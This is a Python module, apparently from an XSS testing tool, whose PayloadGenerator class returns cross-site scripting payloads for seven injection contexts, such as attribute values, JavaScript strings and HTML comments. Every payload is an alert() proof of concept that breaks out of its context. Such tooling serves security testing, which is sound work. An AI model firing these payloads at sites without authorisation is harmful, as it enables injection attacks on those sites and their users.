"""
PayloadGenerator: Dynamically generates XSS payloads based on injection context.

This module defines injection contexts and generates appropriate payloads
for each context. The PayloadGenerator adapts payloads based on detected
or user-specified injection positions.
"""

from enum import Enum
from typing import List, Dict
import random
import string


class InjectionContext(Enum):
    """Enum representing different XSS injection contexts."""
    
    # HTML attribute name context: <tag X=value>
    ATTRIBUTE_NAME = "attribute_name"
    
    # HTML attribute value context: <tag attr="X">
    ATTRIBUTE_VALUE = "attribute_value"
    
    # HTML tag name context: <X attr=value>
    TAG_NAME = "tag_name"
    
    # Text node context: <tag>X</tag>
    TEXT_NODE = "text_node"
    
    # JavaScript string context: var x = 'X';
    JS_STRING = "js_string"
    
    # JavaScript code context: eval(X);
    JS_CODE = "js_code"
    
    # Comment context: <!-- X -->
    HTML_COMMENT = "html_comment"


class PayloadGenerator:
    """
    Generates XSS payloads adapted to specific injection contexts.
    
    Each context requires different payload crafting because browser parsing
    rules differ. For example, an attribute-name injection needs different
    escaping than a text-node injection.
    """
    
    def __init__(self, randomize: bool = False):
        """
        Initialize the PayloadGenerator.
        
        Args:
            randomize: If True, adds random data to payloads to bypass caching.
        """
        self.randomize = randomize
    
    def _random_suffix(self) -> str:
        """Generate a random suffix for payload randomization."""
        if not self.randomize:
            return ""
        return "".join(random.choices(string.ascii_lowercase + string.digits, k=4))
    
    def generate_payloads(self, context: InjectionContext) -> List[str]:
        """
        Generate a list of payloads suitable for the given context.
        
        Args:
            context: The InjectionContext enum value.
            
        Returns:
            A list of payload strings tailored to the context.
        """
        suffix = self._random_suffix()
        
        if context == InjectionContext.ATTRIBUTE_NAME:
            return self._generate_attribute_name_payloads(suffix)
        elif context == InjectionContext.ATTRIBUTE_VALUE:
            return self._generate_attribute_value_payloads(suffix)
        elif context == InjectionContext.TAG_NAME:
            return self._generate_tag_name_payloads(suffix)
        elif context == InjectionContext.TEXT_NODE:
            return self._generate_text_node_payloads(suffix)
        elif context == InjectionContext.JS_STRING:
            return self._generate_js_string_payloads(suffix)
        elif context == InjectionContext.JS_CODE:
            return self._generate_js_code_payloads(suffix)
        elif context == InjectionContext.HTML_COMMENT:
            return self._generate_html_comment_payloads(suffix)
        else:
            return self._generate_generic_payloads(suffix)
    
    def _generate_attribute_name_payloads(self, suffix: str) -> List[str]:
        """
        Generate payloads for attribute-name context.
        
        Example: <tag PAYLOAD=value>
        
        In this context, the payload becomes an attribute name. We break out
        of the previous attribute and inject a new attribute.
        """
        payloads = [
            f"xss{suffix} onload=alert('xss')",
            f"xss{suffix} onerror=alert('xss')",
            f"onclick{suffix}=alert('xss')",
            f"onfocus{suffix}=alert('xss') autofocus",
        ]
        return payloads
    
    def _generate_attribute_value_payloads(self, suffix: str) -> List[str]:
        """
        Generate payloads for attribute-value context.
        
        Example: <tag attr="PAYLOAD">
        
        In this context, we need to break out of the quoted value and inject
        a new attribute with a handler.
        """
        payloads = [
            f'" onload=alert("xss{suffix}") x="',
            f"' onload=alert('xss{suffix}') x='",
            f'" onerror=alert("xss{suffix}") x="',
            f"' onerror=alert('xss{suffix}') x='",
            f'" onmouseover=alert("xss{suffix}") x="',
        ]
        return payloads
    
    def _generate_tag_name_payloads(self, suffix: str) -> List[str]:
        """
        Generate payloads for tag-name context.
        
        Example: <PAYLOAD attr=value>
        
        Here we inject a tag name that triggers handlers on load.
        """
        payloads = [
            f"img src=x onerror=alert('xss{suffix}')",
            f"svg onload=alert('xss{suffix}')",
            f"body onload=alert('xss{suffix}')",
            f"iframe onload=alert('xss{suffix}')",
            f"script>alert('xss{suffix}')</script",
        ]
        return payloads
    
    def _generate_text_node_payloads(self, suffix: str) -> List[str]:
        """
        Generate payloads for text-node context.
        
        Example: <tag>PAYLOAD</tag>
        
        In text nodes, we can inject HTML tags directly.
        """
        payloads = [
            f"<img src=x onerror=alert('xss{suffix}')>",
            f"<svg onload=alert('xss{suffix}')>",
            f"<iframe onload=alert('xss{suffix}')>",
            f"<body onload=alert('xss{suffix}')>",
            f"<script>alert('xss{suffix}')</script>",
        ]
        return payloads
    
    def _generate_js_string_payloads(self, suffix: str) -> List[str]:
        """
        Generate payloads for JavaScript string context.
        
        Example: var x = 'PAYLOAD';
        
        We need to break out of the string and inject code.
        """
        payloads = [
            f"';alert('xss{suffix}');//",
            f"\"\\u003c/script\\u003e\\u003cscript\\u003ealert('xss{suffix}')\\u003c/script\\u003e\"",
            f"'+alert('xss{suffix}')+'",
            f"` + alert('xss{suffix}') + `",
        ]
        return payloads
    
    def _generate_js_code_payloads(self, suffix: str) -> List[str]:
        """
        Generate payloads for JavaScript code context.
        
        Example: eval(PAYLOAD)
        
        Direct code execution; we inject function calls.
        """
        payloads = [
            f"alert('xss{suffix}')",
            f"window.location='javascript:alert(\"xss{suffix}\")'",
            f"fetch('/').then(r=>alert('xss{suffix}'))",
        ]
        return payloads
    
    def _generate_html_comment_payloads(self, suffix: str) -> List[str]:
        """
        Generate payloads for HTML comment context.
        
        Example: <!-- PAYLOAD -->
        
        We need to break out of the comment and inject HTML/JS.
        """
        payloads = [
            f"--><img src=x onerror=alert('xss{suffix}')><!--",
            f"--><script>alert('xss{suffix}')</script><!--",
            f"--><svg onload=alert('xss{suffix}')><!--",
        ]
        return payloads
    
    def _generate_generic_payloads(self, suffix: str) -> List[str]:
        """
        Generate generic payloads for unknown contexts.
        
        These are common XSS payloads that work in many contexts.
        """
        payloads = [
            f"<img src=x onerror=alert('xss{suffix}')>",
            f"<script>alert('xss{suffix}')</script>",
            f"'\"><img src=x onerror=alert('xss{suffix}')>",
        ]
        return payloads
    
    @staticmethod
    def get_all_contexts() -> List[InjectionContext]:
        """Return all available injection contexts."""
        return list(InjectionContext)
    
    def generate_payload_dict(self) -> Dict[str, List[str]]:
        """
        Generate payloads for all contexts.
        
        Returns:
            A dictionary mapping context names to payload lists.
        """
        result = {}
        for context in self.get_all_contexts():
            result[context.value] = self.generate_payloads(context)
        return result
